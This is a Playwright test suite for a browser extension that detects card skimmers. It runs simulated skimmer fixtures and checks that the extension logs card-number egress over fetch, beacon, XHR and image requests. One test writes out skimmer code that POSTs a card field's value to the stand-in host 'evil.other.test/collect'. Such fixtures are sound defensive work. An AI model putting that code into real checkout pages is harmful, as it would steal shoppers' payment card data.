import {
  chromium,
  expect,
  test,
  type BrowserContext,
  type Page,
  type Worker,
} from "@playwright/test";
import { resolve } from "node:path";
import { makeLuhnNumber } from "../helpers";

/**
 * Reads outgoing-hint/score state through the extension's test log
 * (chrome.storage.session via the service worker), never page DOM events.
 */

interface LogEntry {
  ruleId: string;
  severity: string;
  channel: string;
  destination: string | null;
  lastActivity?: string | null;
  elapsedMs?: number | null;
  ts: number;
}

let context: BrowserContext;
let worker: Worker;

async function readLogs(): Promise<LogEntry[]> {
  return (await worker.evaluate(async (key) => {
    const items = await chrome.storage.session.get(key);
    const value = items[key];
    return Array.isArray(value) ? value : [];
  }, "cardguard-test-logs")) as LogEntry[];
}

async function resetLogs(): Promise<void> {
  await worker.evaluate(async (key) => {
    await chrome.storage.session.set({ [key]: [] });
  }, "cardguard-test-logs");
}

test.beforeAll(async () => {
  const extensionPath = resolve(process.cwd(), "dist/chrome");
  context = await chromium.launchPersistentContext("", {
    channel: "chromium",
    headless: true,
    args: [
      `--disable-extensions-except=${extensionPath}`,
      `--load-extension=${extensionPath}`,
      "--host-resolver-rules=MAP * 127.0.0.1",
    ],
  });
  await context.route("http://evil.other.test/**", (route) =>
    route.fulfill({ status: 204 }),
  );
  await context.route("https://js.stripe.com/**", (route) =>
    route.fulfill({
      status: 200,
      contentType: "text/html",
      body: `<!doctype html>
        <form><label for="card">Card number</label>
          <input id="card" autocomplete="cc-number" />
          <button type="button">Continue</button>
        </form>
        <script>
          const field = document.querySelector("#card");
          field.addEventListener("blur", () => {
            void fetch("https://js.stripe.com/collect", {
              method: "POST",
              mode: "no-cors",
              body: field.value
            });
          });
        </script>`,
    }),
  );
  const warm = await context.newPage();
  await warm.goto("http://shop.example.test:4173/health");
  worker =
    context
      .serviceWorkers()
      .find((sw) => sw.url().includes("background.js")) ??
    (await context.waitForEvent("serviceworker", {
      predicate: (sw) => sw.url().includes("background.js"),
    }));
  await warm.close();
});

test.beforeEach(async () => {
  await resetLogs();
});

test.afterAll(async () => {
  await context.close();
});

async function openFixture(page: Page, fixture: string): Promise<void> {
  await page.goto(
    `http://shop.example.test:4173/fixtures/skimmer-sim/${fixture}.html`,
  );
}

interface OutgoingHint {
  destinationOrigin: string;
  channel: string;
  typedMatch: boolean;
  cardLike: boolean;
  lastActivity: string | null;
  elapsedMs: number | null;
}

async function latestReport(): Promise<OutgoingHint | undefined> {
  const entries = await readLogs();
  const hits = entries.filter(
    (entry) =>
      entry.channel === "fetch" ||
      entry.channel === "xhr" ||
      entry.channel === "beacon" ||
      entry.channel === "websocket" ||
      entry.channel === "image",
  );
  const latest = hits.at(-1);
  if (!latest) {
    return undefined;
  }
  return {
    destinationOrigin: latest.destination ?? "",
    channel: latest.channel,
    typedMatch: latest.ruleId === "typed-card-egress",
    cardLike: latest.ruleId === "typed-card-egress" || latest.ruleId === "cross-origin-card-payload",
    lastActivity: latest.lastActivity ?? null,
    elapsedMs: latest.elapsedMs ?? null,
  };
}

async function expectTypedEgress(
  _page: Page,
  channel: OutgoingHint["channel"],
  activity: OutgoingHint["lastActivity"],
  cardNumber: string,
): Promise<void> {
  await expect
    .poll(async () => (await latestReport())?.channel)
    .toBe(channel);
  const report = await latestReport();
  expect(report).toMatchObject({
    destinationOrigin: "http://evil.other.test",
    channel,
    typedMatch: true,
    cardLike: true,
    lastActivity: activity,
  });
  expect(report?.elapsedMs).toEqual(expect.any(Number));
  expect(report?.elapsedMs).toBeGreaterThanOrEqual(0);
  expect(JSON.stringify(report)).not.toContain(cardNumber);
  await expect
    .poll(async () =>
      (await readLogs()).some((entry) => entry.ruleId === "typed-card-egress"),
    )
    .toBe(true);
}

test("reports typed card matches sent by fetch", async () => {
  const page = await context.newPage();
  await openFixture(page, "fetch");
  const cardNumber = makeLuhnNumber("4", 16);
  await page.locator("#card").fill(cardNumber);
  await page.getByRole("button", { name: "Continue" }).click();

  await expectTypedEgress(page, "fetch", "blur", cardNumber);
  await page.close();
});

test("reports typed card matches sent by sendBeacon", async () => {
  const page = await context.newPage();
  await openFixture(page, "beacon");
  const cardNumber = makeLuhnNumber("4", 16);
  await page.locator("#card").fill(cardNumber);
  await page.getByRole("button", { name: "Continue" }).click();

  await expectTypedEgress(page, "beacon", "submit", cardNumber);
  await page.close();
});

test("reports typed card matches sent by XHR", async () => {
  const page = await context.newPage();
  await openFixture(page, "xhr");
  const cardNumber = makeLuhnNumber("4", 16);
  await page.locator("#card").fill(cardNumber);
  await page.getByRole("button", { name: "Continue" }).click();

  await expectTypedEgress(page, "xhr", "click", cardNumber);
  await page.close();
});

test("skips oversized binary uploads instead of inspecting them", async () => {
  const page = await context.newPage();
  await openFixture(page, "large-upload");
  await page.getByRole("button", { name: "Upload" }).click();
  await page.waitForTimeout(1_000);

  const logs = await readLogs();
  expect(
    logs.filter((entry) => entry.channel !== "state" && entry.channel !== "aggregated"),
  ).toEqual([]);
  expect(
    logs.some((entry) => entry.ruleId === "cross-origin-card-payload"),
  ).toBe(false);
  await page.close();
});

test("tracks typed digits from shadow-DOM card fields (composedPath)", async () => {
  const page = await context.newPage();
  await openFixture(page, "shadow-exfil");
  const cardNumber = makeLuhnNumber("4", 16);

  const shadowField = page.locator("#card");
  await shadowField.fill(cardNumber);
  await shadowField.blur();
  await page.getByRole("button", { name: "Continue" }).click();

  await expectTypedEgress(page, "fetch", "click", cardNumber);
  await page.close();
});

test("finds a typed PAN padded into the middle of a large text body", async () => {
  const page = await context.newPage();
  await openFixture(page, "large-text");
  const cardNumber = makeLuhnNumber("4", 16);
  await page.locator("#card").fill(cardNumber);
  await page.getByRole("button", { name: "Upload" }).click();

  await expect
    .poll(async () => (await latestReport())?.channel)
    .toBe("fetch");
  const report = await latestReport();
  expect(report).toMatchObject({
    destinationOrigin: "http://evil.other.test:8080",
    channel: "fetch",
    typedMatch: true,
    cardLike: true,
    lastActivity: "click",
  });
  expect(JSON.stringify(report)).not.toContain(cardNumber);
  await page.close();
});

test("reports typed card matches sent by a new Image pixel", async () => {
  const page = await context.newPage();
  await openFixture(page, "image");
  const cardNumber = makeLuhnNumber("4", 16);
  await page.locator("#card").fill(cardNumber);
  await page.getByRole("button", { name: "Continue" }).click();

  await expectTypedEgress(page, "image", "blur", cardNumber);
  await page.close();
});

test("detects card-like values assigned to unrelated inputs", async () => {
  const page = await context.newPage();
  await openFixture(page, "script-assignment");
  const cardNumber = makeLuhnNumber("4", 16);

  await page.evaluate(async (digits) => {
    const field = document.querySelector<HTMLInputElement>("#unrelated");
    if (!field) {
      throw new Error("fixture input missing");
    }
    field.value = digits;
    await fetch("http://evil.other.test/collect", {
      method: "POST",
      mode: "no-cors",
      body: field.value,
    });
  }, cardNumber);

  await expect
    .poll(async () => (await latestReport())?.channel)
    .toBe("fetch");
  const report = await latestReport();
  expect(report?.typedMatch).toBe(false);
  expect(report?.cardLike).toBe(true);
  expect(JSON.stringify(report)).not.toContain(cardNumber);
  await page.close();
});

test("allows a legitimate processor-origin post without a page warning", async () => {
  const page = await context.newPage();
  await openFixture(page, "legit-processor");
  await expect
    .poll(() =>
      page
        .frames()
        .some((frame) => frame.url().startsWith("https://js.stripe.com/")),
    )
    .toBe(true);
  const processorFrame = page
    .frames()
    .find((frame) => frame.url().startsWith("https://js.stripe.com/"));
  if (!processorFrame) {
    throw new Error("Processor iframe did not load");
  }

  const cardNumber = makeLuhnNumber("4", 16);
  await processorFrame.locator("#card").fill(cardNumber);
  await processorFrame.getByRole("button", { name: "Continue" }).click();

  // The content script suppresses processor-origin destinations before
  // reporting, so the honest assertion is: no typed-egress warning at all.
  await page.waitForTimeout(1_000);
  await expect
    .poll(async () =>
      (await readLogs()).some(
        (entry) => entry.channel === "fetch",
      ),
    )
    .toBe(false);
  const logs = await readLogs();
  expect(
    logs.some((entry) => entry.ruleId === "typed-card-egress"),
  ).toBe(false);
  await page.close();
});

test("dead handshake: ping/ready oracles get no hook response", async () => {
  const page = await context.newPage();
  await page.goto("http://shop.example.test:4173/fixtures/plain-top-level.html");
  await page.waitForTimeout(500);

  const readySeen = await page.evaluate(() => new Promise<boolean>((resolve) => {
    let hit = false;
    document.addEventListener("cardguard-hook-ready", () => {
      hit = true;
    });
    // The removed oracle: old hooks re-announced the secret report name on
    // ping. Dispatching ping must produce no hook-generated ready. (We do
    // NOT dispatch ready ourselves — that would be a self-echo.)
    document.dispatchEvent(new CustomEvent("cardguard-hook-ping"));
    setTimeout(() => resolve(hit), 400);
  }));

  expect(readySeen).toBe(false);
  await page.close();
});

test("legit same-origin fetch checkout after submit is not flagged", async () => {
  const page = await context.newPage();
  await page.goto("http://shop.example.test:4173/fixtures/legit-same-origin.html");
  await page.waitForFunction("window.__cgReady === true");
  const cardNumber = makeLuhnNumber("4", 16);
  await page.locator("#card").fill(cardNumber);
  await page.getByRole("button", { name: "Pay" }).click();
  await page.waitForTimeout(1_500);

  const logs = await readLogs();
  const egress = logs.filter(
    (entry) =>
      entry.ruleId === "typed-card-egress" ||
      entry.ruleId === "cross-origin-card-payload" ||
      entry.ruleId === "same-domain-card-payload",
  );
  expect(egress).toEqual([]);
  await page.close();
});

test("legit api-subdomain fetch checkout after submit is not flagged", async () => {
  const page = await context.newPage();
  await page.goto("http://shop.example.test:4173/fixtures/legit-api-subdomain.html");
  await page.waitForFunction("window.__cgReady === true");
  const cardNumber = makeLuhnNumber("4", 16);
  await page.locator("#card").fill(cardNumber);
  await page.getByRole("button", { name: "Pay" }).click();
  await page.waitForTimeout(1_500);

  const logs = await readLogs();
  const egress = logs.filter(
    (entry) =>
      entry.ruleId === "typed-card-egress" ||
      entry.ruleId === "cross-origin-card-payload" ||
      entry.ruleId === "same-domain-card-payload",
  );
  expect(egress).toEqual([]);
  await page.close();
});

test("skimmer beacon to its own origin on blur stays high", async () => {
  const page = await context.newPage();
  await openFixture(page, "beacon-blur");
  const cardNumber = makeLuhnNumber("4", 16);
  await page.locator("#card").fill(cardNumber);
  await page.locator("#card").evaluate((el) => (el as HTMLInputElement).blur());

  await expect
    .poll(async () => (await latestReport())?.channel)
    .toBe("beacon");
  const report = await latestReport();
  expect(report).toMatchObject({
    destinationOrigin: "http://evil.other.test:8080",
    channel: "beacon",
    typedMatch: true,
    cardLike: true,
    lastActivity: "blur",
  });
  expect(JSON.stringify(report)).not.toContain(cardNumber);
  await page.close();
});
